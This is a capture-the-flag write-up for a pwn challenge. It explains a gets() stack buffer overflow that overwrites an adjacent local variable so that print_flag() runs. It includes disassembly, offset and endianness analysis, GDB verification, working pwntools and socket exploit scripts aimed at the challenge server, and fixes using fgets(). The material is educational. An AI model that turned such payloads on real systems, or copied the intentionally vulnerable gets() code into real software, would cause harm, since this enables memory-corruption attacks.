# SigPwny CTF — 1-Manipulate

## Stack Buffer Overflow → Data-Oriented Exploitation (No Control-Flow Hijack Needed)

| | |
|---|---|
| **Category** | Pwn / Binary Exploitation |
| **Vulnerability** | Stack-based buffer overflow in `gets()` |
| **Exploitation technique** | Data-oriented exploitation — overwrite an adjacent local variable, not the return address |
| **Architecture** | x86-64, little-endian |
| **Goal** | Change a local `uint64_t number` from `0xdeadbeef` to `0xcafebabe` so the program's own `if` branch runs `print_flag()` |
| **Author:**  |  Gantosay |

This is one of the gentlest possible introductions to stack overflows: there is no return-address overwrite, no ROP chain, and no shellcode. The entire exploit is "overflow a buffer just far enough to land on the *next* variable, and give that variable the value the program is already looking for."

---

## 1. Binary Inspection

```bash
$ file challenge
challenge: ELF 64-bit LSB pie executable, x86-64, version 1 (SYSV), dynamically
           linked, BuildID[sha1]=..., for GNU/Linux 3.2.0, with debug_info, not stripped
```

The binary ships with debug info and symbol names (`main`, `setup`, `print_flag`), so there's no reversing to do to find the entry points — only to understand what the compiler did with the stack.

### Security properties

```bash
readelf -h challenge | grep Type               # DYN -> PIE enabled
readelf --dyn-syms challenge | grep stack_chk  # (no output) -> no canary
readelf -lW challenge | grep GNU_STACK         # RW -> NX enabled
readelf -d challenge | grep -i 'BIND_NOW\|NOW' # BIND_NOW present -> Full RELRO
```

| Protection | Status | Relevant? |
|---|---|---|
| **PIE** | Enabled | No — we never use an absolute address, only a relative stack offset |
| **Stack Canary** | **Disabled** | Not needed anyway — we stop short of the canary and the return address entirely |
| **NX** | Enabled | No — we're not injecting or running shellcode |
| **RELRO** | **Full** (`BIND_NOW` present) | No — we never touch the GOT |

This table matters more than it might look at first glance: **every mitigation present on this binary is designed to stop a different class of attack.** Canaries and RELRO defend control-flow and the GOT; PIE and ASLR defend absolute addresses; NX defends against running injected code. None of them defend an ordinary local variable sitting a few bytes away from an unbounded buffer — which is exactly the gap this exploit lives in. We'll come back to this with more detail in section 12.

---

## 2. Source Code

```c
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>

void setup() {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    setvbuf(stdin,  NULL, _IONBF, 0);
}

void print_flag() {
    char c;
    FILE *f = fopen("flag.txt", "r");

    while ((c = fgetc(f)) != EOF) {
        putc(c, stdout);
    }
}

int main() {
    char name[40];

    // An 8-byte integer that happens to live right after `name` on the stack.
    uint64_t number = 0xdeadbeef;

    setup();

    puts("Welcome to the overflow challenge!");
    puts("If you can change the number to 0xcafebabe, you win!");
    puts("What's your name?");

    gets(name);

    if (number == 0xcafebabe) {
        print_flag();
    } else {
        printf("The number is 0x%lx right now.\nTry again!\n", number);
    }

    return 0;
}
```

(The exact wording of the three prompt strings above was confirmed against the compiled `.rodata` section rather than assumed, which is good practice whenever source isn't guaranteed to match the binary byte-for-byte.)

### The vulnerability, in one line

```c
gets(name);
```

`gets()` reads a line from `stdin` into `name` **with no length limit whatsoever** — it has no size parameter to even *tell* it where the buffer ends. It keeps writing bytes until it sees a newline or EOF, no matter how far past `name[40]` that takes it. (This is precisely why `gets()` was removed from the C11 standard library entirely — there is no way to call it safely.)

### Why this challenge is interesting

The program's success condition is just:

```c
if (number == 0xcafebabe) {
    print_flag();
}
```

`number` is a completely ordinary local variable — not a return address, not a saved frame pointer, not a function pointer. If we can land our overflow exactly on `number` and write the right bytes, the `if` condition becomes true *on its own*, using code the program already contains. We never need to redirect execution anywhere; the program redirects itself.

---

## 3. Full Disassembly of `main()`

```asm
00000000000012c7 <main>:
  12c7: endbr64
  12cb: push   rbp
  12cc: mov    rbp,rsp
  12cf: sub    rsp,0x30                 ; 48 bytes of local stack space

  ; ---- initialize `number` -----------------------------------------------
  12d3: mov    eax,0xdeadbeef
  12d8: mov    QWORD PTR [rbp-0x8],rax  ; number = 0xdeadbeef   <- our target

  ; ---- setup() + three prompt lines ---------------------------------------
  12dc: mov    eax,0x0
  12e1: call   1209 <setup>
  12e6: lea    rax,[rip+0xd2b]          ; "Welcome to the overflow challenge!"
  12ed: mov    rdi,rax
  12f0: call   10b0 <puts@plt>
  12f5: lea    rax,[rip+0xd44]          ; "If you can change the number to 0xcafebabe, you win!"
  12fc: mov    rdi,rax
  12ff: call   10b0 <puts@plt>
  1304: lea    rax,[rip+0xd6a]          ; "What's your name?"
  130b: mov    rdi,rax
  130e: call   10b0 <puts@plt>

  ; ---- the vulnerable read --------------------------------------------------
  1313: lea    rax,[rbp-0x30]           ; &name   <- our buffer
  1317: mov    rdi,rax
  131a: call   10f0 <gets@plt>

  ; ---- the comparison that decides everything --------------------------------
  131f: mov    eax,0xcafebabe
  1324: cmp    QWORD PTR [rbp-0x8],rax  ; number == 0xcafebabe ?
  1328: jne    1336 <main+0x6f>         ; not equal -> failure branch

  ; ---- success branch -----------------------------------------------------------
  132a: mov    eax,0x0
  132f: call   126e <print_flag>
  1334: jmp    1351 <main+0x8a>

  ; ---- failure branch -------------------------------------------------------------
  1336: mov    rax,QWORD PTR [rbp-0x8]
  133a: mov    rsi,rax
  133d: lea    rax,[rip+0xd44]          ; "The number is 0x%lx right now.\nTry again!\n"
  1344: mov    rdi,rax
  1347: mov    eax,0x0
  134c: call   10c0 <printf@plt>

  1351: mov    eax,0x0
  1356: leave
  1357: ret
```

### Why the two key addresses are `rbp-0x30` and `rbp-0x8`

```asm
mov QWORD PTR [rbp-0x8],rax    ; number lives here
...
lea rax,[rbp-0x30]             ; name's address, passed into gets()
```

These two lines, on their own, give us everything we need:

```text
name   = [rbp - 0x30]
number = [rbp - 0x08]
```

### Why `EAX`, not `RAX`, for the constants

```asm
mov eax,0xdeadbeef
mov eax,0xcafebabe
```

Both `0xdeadbeef` and `0xcafebabe` are 32-bit immediates, so the compiler loads them into the 32-bit sub-register `EAX`. On x86-64, **any write to a 32-bit register automatically zero-extends into the full 64-bit register** — this is an architectural guarantee, not a compiler quirk. So after `mov eax,0xdeadbeef`:

```text
RAX = 0x00000000deadbeef
```

and the following `mov QWORD PTR [rbp-0x8],rax` stores all eight of those bytes — four meaningful bytes, four zero bytes — into `number`. This single ABI detail is what makes "only overwrite 4 bytes" a valid strategy in section 5: the upper half of the slot is already zero, we never have to fight it.

### The comparison itself

```asm
mov eax,0xcafebabe
cmp QWORD PTR [rbp-0x8],rax
jne 1336
```

`cmp` with the `QWORD PTR` qualifier compares **all 8 bytes** of `number` against all 8 bytes of `RAX` (`0x00000000cafebabe`). `jne` ("jump if not equal") reads the Zero Flag that `cmp` just set: if `number` differs from `0xcafebabe` *anywhere in its 8 bytes*, we fall into the failure branch. This is exactly why the upper 4 bytes being correctly zero matters — a stray non-zero byte up there would make the comparison fail even if the lower 4 bytes were perfect.

---

## 4. Calculating the Exact Offset

We now have both addresses straight from the disassembly:

```text
name   starts at rbp - 0x30
number starts at rbp - 0x08
```

The distance between them is simply:

```text
0x30 - 0x08 = 0x28  =  40 (decimal)
```

So the **first 40 bytes we send land inside `name`**, and **byte 41 onward lands exactly on `number`**.

```text
Higher addresses
+----------------------------+
| Saved Return Address        |  [rbp + 0x8]
+----------------------------+
| Saved RBP                   |  [rbp + 0x0]
+----------------------------+
| number (8 bytes)            |  [rbp - 0x8]   <- target
+----------------------------+
| (8 bytes, unused padding)   |
+----------------------------+
| name (40 bytes)              |  [rbp - 0x30]  <- gets() writes here
+----------------------------+
Lower addresses
```

Two things worth internalizing here, since they generalize to almost every overflow challenge you'll meet after this one:

1. **The compiler reserved 48 bytes (`sub rsp, 0x30`) for a 40-byte array.** The extra 8 bytes are alignment/padding the compiler chose, not anything `name[40]` asked for. If we had assumed "buffer is 40 bytes, so the next variable must start at +40" purely from the C source, we'd have been *right* here only by coincidence — the only way to know for certain is to read the addresses the compiler actually assigned, which is exactly what we just did.
2. **Source-code declaration order is not memory-layout order**, in general. It happened to match here (`name` declared first, sits at the lower address; `number` declared second, sits at the higher address) — but compilers are free to reorder, pad, or interleave stack locals however they like. Always verify from the disassembly.

---

## 5. Byte Order: Why We Send `be ba fe ca`, Not `ca fe ba be`

`number` is an 8-byte little-endian integer. In little-endian encoding, **the least-significant byte is stored at the lowest address**.

### Current value

```text
number = 0x00000000deadbeef
```

```text
offset:   +0   +1   +2   +3   +4   +5   +6   +7
bytes:    ef   be   ad   de   00   00   00   00
```

### Target value

```text
number = 0x00000000cafebabe
```

```text
offset:   +0   +1   +2   +3   +4   +5   +6   +7
bytes:    be   ba   fe   ca   00   00   00   00
```

So the four bytes we actually need to *write* — in the order we send them — are:

```text
be ba fe ca
```

In Python:

```python
b"\xbe\xba\xfe\xca"
```

### Why only 4 of the 8 bytes need writing

We never touch offsets `+4` through `+7`. They were already `00 00 00 00` from `0x00000000deadbeef`'s zero-extended upper half (section 3), and they need to be `00 00 00 00` for `0x00000000cafebabe` too. Overwriting fewer bytes than the full variable, whenever the untouched bytes already happen to hold the value you need, is a small but genuinely useful habit — fewer bytes sent means less that can go wrong, and it keeps the payload easy to read at a glance.

---

## 6. Building the Payload

Two facts, combined:

1. `number` begins exactly **40 bytes** after the start of `name`.
2. We need to write **4 bytes**, `be ba fe ca`, right there.

```python
payload  = b"A" * 40          # fills `name` and the 8-byte padding gap exactly
payload += b"\xbe\xba\xfe\xca"  # overwrites the low 4 bytes of `number`
payload += b"\n"               # gets() needs a newline to terminate the read
```

```text
+--------------------------------------+
| 40 x 'A'   (padding, lands in `name`)  |
+--------------------------------------+
| be ba fe ca   (new value of `number`)  |
+--------------------------------------+
| \n            (terminates gets())      |
+--------------------------------------+
```

### What the trailing newline actually does

`gets()` reads until it hits `\n` or EOF — it reads the newline *off* the input stream, but does **not** write it into the destination buffer. Instead, immediately after copying our last real byte, it writes a single NUL terminator (`\x00`) right after it. So what actually lands in memory is:

```text
name:    41 41 41 41 ... 41 41     (40 bytes of 'A')
number:  be ba fe ca 00 00 00 00
                      ^^^^^^^^^^^
                      the 4 bytes we never sent, still zero from initialization —
                      plus the implicit NUL terminator landing right where a zero
                      byte needed to be anyway
```

In other words, `gets()`'s own NUL terminator conveniently helps us rather than hurting us, because it lands exactly on a byte that was already supposed to be zero.

### As a standalone file, for local testing

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*40 + b"\xbe\xba\xfe\xca\n")' > payload.bin
xxd payload.bin
```

```text
00000000: 4141 4141 4141 4141 4141 4141 4141 4141
00000010: 4141 4141 4141 4141 4141 4141 4141 4141
00000020: 4141 4141 4141 4141 beba feca 0a
```

45 bytes total: 40 padding + 4 payload + 1 newline.

---

## 7. Verifying with GDB

Since the binary is unstripped and compiled with debug info, this is a very comfortable binary to confirm under GDB with symbolic breakpoints.

### Confirm the layout

```gdb
disassemble main
```

reproduces exactly the instructions annotated in section 3 (addresses will be PIE-relocated at runtime, e.g. `main+12`/`main+76`/`main+88` instead of fixed file offsets, but the *relative* layout — and therefore the 40-byte offset — never changes, which is exactly why PIE doesn't matter for this exploit; see section 12).

### Break right after `gets()` returns

```gdb
break *main+88
run < payload.bin
```

`main+88` is the instruction right after `call gets@plt` — the first point where the overflow has already happened and we can inspect its effect.

### Confirm the overwrite

```gdb
(gdb) p/x number
$1 = 0xcafebabe

(gdb) x/8bx &number
0x7fffffffe0f8:  0xbe  0xba  0xfe  0xca  0x00  0x00  0x00  0x00
```

This is byte-for-byte what section 5 predicted: the low 4 bytes are our payload, the high 4 bytes are the zeros that were already there.

### Continue and watch the branch get taken

```gdb
(gdb) continue
```

Execution proceeds past the `cmp`/`jne` pair with the Zero Flag set, skips the failure branch entirely, and calls `print_flag()`.

---

## 8. Why the Local Run Segfaults (and Why That's Actually Good News)

Continuing from the breakpoint above, on a local machine without a `flag.txt` present you'll typically see:

```text
Program received signal SIGSEGV, Segmentation fault.
0x... in _IO_getc (fp=0x0)
```

with a backtrace through `print_flag` → `main`. Reading `print_flag()` again explains exactly why:

```c
FILE *f = fopen("flag.txt", "r");

while ((c = fgetc(f)) != EOF) {
    putc(c, stdout);
}
```

If `flag.txt` doesn't exist in the current working directory, `fopen()` returns `NULL` — and the code never checks for that. `fgetc(NULL)` then dereferences a null `FILE*` internally, which is what the kernel reports as `fp=0x0` in the backtrace, and the process dies with `SIGSEGV`.

**This crash is actually proof the exploit worked.** The backtrace shows the call chain `main → print_flag → fgetc`, meaning the program already passed the `cmp`/`jne` check and entered the success branch — it crashed *inside the reward*, not before reaching it. On the real challenge server, `flag.txt` exists in the working directory, `fopen()` succeeds, and the same payload prints the flag instead of crashing.

(As a side note for completeness: `print_flag()` stores each `fgetc()` result — which is an `int`, specifically so it can represent `EOF` distinctly from every valid byte value — into a `char c` before comparing it to `EOF`. This loses the top bits of the `int`, which is a classic subtle correctness bug in exactly this kind of loop. It happens not to break this particular challenge for an ordinary ASCII flag, but it's worth recognizing the pattern — `int c; while ((c = fgetc(f)) != EOF)` is the version of this loop that's actually correct.)

---

## 9. Exploit Scripts

### 9.1 Local, with `pwntools`

```python
#!/usr/bin/env python3
from pwn import *

context.clear(arch='amd64', os='linux')

OFFSET      = 40
TARGET_LE   = b"\xbe\xba\xfe\xca"   # little-endian encoding of 0xcafebabe

payload  = b"A" * OFFSET
payload += TARGET_LE
# pwntools' sendline() appends the trailing \n that gets() needs; no need to add it ourselves.

io = process('./challenge')
io.recvuntil(b"What's your name?\n")
io.sendline(payload)
io.interactive()
```

### 9.2 Remote, with `pwntools`

```python
#!/usr/bin/env python3
from pwn import *

context.clear(arch='amd64', os='linux')

HOST = 'chal.sigpwny.com'
PORT = 1388     

OFFSET    = 40
TARGET_LE = b"\xbe\xba\xfe\xca"

payload  = b"A" * OFFSET
payload += TARGET_LE

io = remote(HOST, PORT)
io.recvuntil(b"What's your name?\n")
io.sendline(payload)
flag = io.recvall(timeout=5).decode(errors='replace')
print(flag)
```

Both scripts are identical except for how the connection is opened (`process(...)` vs `remote(HOST, PORT)`) — which is the whole point of writing exploits against `pwntools`'s `tube` abstraction: the same payload-construction code works unmodified against a local binary or a live service.

### 9.3 Dependency-free version (plain sockets)

If `pwntools` isn't available, the same exploit is only a few lines longer using the standard library directly:

```python
#!/usr/bin/env python3
import socket

HOST = 'chal.sigpwny.com'
PORT = 1388     

OFFSET    = 40
TARGET_LE = b"\xbe\xba\xfe\xca"

payload  = b"A" * OFFSET
payload += TARGET_LE
payload += b"\n"           # gets() needs this to terminate the read


def exploit():
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        print(s.recv(4096).decode(errors='replace'), end='')
        s.sendall(payload)

        while True:
            data = s.recv(4096)
            if not data:
                break
            print(data.decode(errors='replace'), end='')


if __name__ == '__main__':
    exploit()
```

### How the exploit reaches the flag, step by step

1. Connect to the service and read the three prompt lines it sends on connection.
2. Send our 44-byte payload (40 padding + 4 target bytes), followed by a newline.
3. The remote process's `gets(name)` reads the whole line, overflowing `name` by exactly 4 meaningful bytes.
4. Those 4 bytes land precisely on the low half of `number`, turning it into `0xcafebabe`.
5. `cmp QWORD PTR [rbp-0x8],rax` / `jne` now takes the *success* path instead of the failure path.
6. `print_flag()` runs, `fopen("flag.txt", "r")` succeeds on the real server, and its contents are streamed back to us over the same socket.

---

## 10. Why This Is Data-Oriented Exploitation

Most introductory stack-overflow write-ups teach *control-flow hijacking*: overflow a buffer until you reach the saved return address, then redirect `RIP` somewhere of your choosing (a different function, a ROP chain, shellcode).

```text
Buffer Overflow
      |
      v
Overwrite Saved RIP
      |
      v
Redirect Program Execution
```

This challenge is a different, arguably more subtle idea: **the overflow never reaches the return address at all.** We stop well short of it — 40 bytes in, saved RBP and the return address are still 8 and 16 bytes further away, untouched.

```text
Buffer Overflow
      |
      v
Overwrite an Ordinary Local Variable
      |
      v
Satisfy a Condition the Program Already Checks
      |
      v
The Program's Own Code Calls print_flag()
```

We never overwrote:

- the saved frame pointer,
- the saved return address,
- any function pointer,
- any other control-flow metadata.

We overwrote one piece of *ordinary program data* — and let the program's own, already-compiled `if` statement do the rest. This is usually simpler than control-flow hijacking precisely because there's no ROP chain to build and no gadgets to find: the "gadget" we needed was an `if` statement the developer wrote themselves.

---

## 11. Why the Usual Mitigations Don't Stop This

Revisiting the checksec table from section 1, now that we understand the exploit:

**Stack Canary (disabled here, but worth reasoning about even if it were on).** A canary sits *between* the buffer and the saved frame pointer/return address, specifically to catch overflows that reach that far. Our overflow stops at `number`, which the compiler placed *before* where a canary would sit. Even on a canary-protected build, as long as the target variable is closer to the buffer than the canary is, this technique is untouched by that protection — the exploit was never trying to reach the canary in the first place.

**NX (enabled).** NX stops the CPU from *executing* bytes that live in writable memory (like the stack). We never write or jump to shellcode; every instruction that ever executes was already part of the compiled binary. NX has nothing to say about that.

**PIE (enabled).** PIE randomizes the *base address* the binary is loaded at on each run. It does not — and cannot — randomize the layout the compiler chose *within* a single stack frame. `number` is always exactly 40 bytes after the start of `name`, no matter where in memory that frame happens to sit on a given run. Our payload never contains an absolute address, so PIE has nothing to defeat.

**ASLR.** Same reasoning as PIE: ASLR randomizes where things *are*; it doesn't touch the fixed, relative distance between two variables in the same stack frame, which is the only number our exploit actually depends on.

**Full RELRO (present here, confirmed via `BIND_NOW`).** RELRO protects the Global Offset Table from being overwritten after relocations are resolved. We never touch the GOT — we touch a stack variable.

**CET Shadow Stack / IBT (not evaluated here, but worth naming).** These defend *indirect branches* and *return addresses* specifically. Since we never redirect execution anywhere — the program takes a branch it was always capable of taking, using its own already-validated return address — these protections, where present, simply have no attack surface to defend against in this exploit.

The pattern across every single one of these: **each mitigation defends a specific, named target** (the canary, the return address, executable permissions, absolute addresses, the GOT, indirect branches). An overflow that is deliberately aimed at *none* of those targets — at an ordinary `uint64_t` instead — sails straight past all of them, not because it's clever enough to bypass them, but because none of them were ever watching that variable in the first place.

---

## 12. Fixing the Vulnerability

The root cause is `gets()` itself — it is unsafe *by construction*, since it has no way to be told the buffer's size. The fix is to use a function that does:

```c
char name[40];

if (fgets(name, sizeof(name), stdin) == NULL) {
    return 1;
}
```

`fgets()` takes an explicit maximum length and will never write past it, which is precisely the parameter `gets()` is missing.

The second, independent bug — using an `fopen()` result without checking it — should also be fixed:

```c
FILE *f = fopen("flag.txt", "r");

if (f == NULL) {
    perror("fopen");
    return;
}
```

These are two unrelated issues (unsafe input handling vs. missing error handling) that happen to live in the same small program; fixing one does not fix the other.

---

## 13. Summary

| Property | Value |
|---|---|
| Vulnerable function | `gets()` |
| Buffer | `char name[40]` at `[rbp-0x30]` |
| Target variable | `uint64_t number` at `[rbp-0x8]` |
| Initial value | `0xdeadbeef` |
| Target value | `0xcafebabe` |
| Offset (buffer start → target) | **40 bytes** |
| Bytes actually overwritten | 4 (lower half; upper half already zero) |
| Bytes to send | `be ba fe ca` (little-endian) |
| Control-flow hijack required? | **No** |
| Exploitation category | Data-oriented exploitation |

### Final payload

```python
b"A" * 40 + b"\xbe\xba\xfe\xca\n"
```

### Core lesson

A buffer overflow doesn't need to reach the return address to be useful. If an attacker-reachable overflow can land on *any* variable that later participates in a security-relevant decision, overwriting that variable directly is usually the shortest path to the goal — no ROP chain, no gadgets, no bypass of control-flow protections required, because none of those protections were ever guarding that variable in the first place.

---

## 14. Knowledge Check

**Q1. Why is `gets()` dangerous, specifically?**
Because it has no parameter for the destination buffer's size — unlike `fgets()`, there's no safe way to call it at all. It keeps writing until it sees a newline or end-of-file, regardless of how big the buffer actually is.

**Q2. Where did the number 40 come from?**
From the disassembly, not from guessing based on `char name[40]`: the compiler placed `name` at `[rbp-0x30]` and `number` at `[rbp-0x8]`. `0x30 - 0x08 = 0x28 = 40` decimal. It's a coincidence that this matches the array's declared size — the extra 8 bytes the compiler reserved for alignment happen to be exactly absorbed by the gap.

**Q3. Why send `be ba fe ca` instead of `ca fe ba be`?**
x86-64 is little-endian: the least-significant byte of a multi-byte value is stored at the lowest memory address. `0xcafebabe`'s bytes, from lowest to highest address, are `be ba fe ca` — so that's the order we write them in.

**Q4. Why only overwrite 4 of the 8 bytes of `number`?**
`number` is a `uint64_t`, but both `0xdeadbeef` and `0xcafebabe` are 32-bit values. Loading either one into the 32-bit register `EAX` automatically zeroes the upper 32 bits of `RAX` (a guaranteed x86-64 behavior), so the upper 4 bytes of `number` are already `00 00 00 00` before we send anything — and they need to stay exactly that for the target value too.

**Q5. The local run crashed with a segfault right after we thought we won — did the exploit fail?**
No — the opposite. The crash happened *inside* `print_flag()`, because the local test environment had no `flag.txt` for `fopen()` to open, and the program doesn't check for that. The crash's own backtrace (`main → print_flag → fgetc`) is proof the `cmp`/`jne` check already succeeded and the success branch was already running. On the real server, where `flag.txt` exists, the exact same payload prints the flag instead.

**Q6. Did we ever need to control `RIP` (the instruction pointer)?**
No. We changed one local variable and let the program's pre-existing `if` statement make the decision for us. That's the whole definition of data-oriented exploitation: change the data a decision depends on, rather than hijacking the decision mechanism itself.

**Q7. The binary has NX, PIE, and Full RELRO enabled — why didn't any of them stop this?**
Each one defends a specific, different target that this exploit never touches: NX stops *executing* injected code (we execute none), PIE/ASLR randomize *absolute addresses* (we only ever use a fixed, relative offset between two stack variables), and Full RELRO protects the *GOT* (we never go near it). The only thing missing here is a stack canary — but even that would only have mattered if our overflow needed to reach past `number`, which it never did.

---

## 15. Conclusion

`1-Manipulate` is a clean demonstration that "buffer overflow" and "hijack the return address" are not synonyms. Once `gets()` lets us write past `name[40]`, the very next thing in memory — an 8-byte `uint64_t` sitting 40 bytes in — is a perfectly good target on its own. No shellcode, no ROP chain, and no bypass of any enabled protection was necessary, because the exploit never went looking for anything those protections were built to guard.

The real skill this challenge builds isn't a specific technique — it's the habit of asking, every time you find an overflow: **"what else is sitting within reach, and does the program already trust it?"** Sometimes the answer is a return address. Here, it was simpler than that.
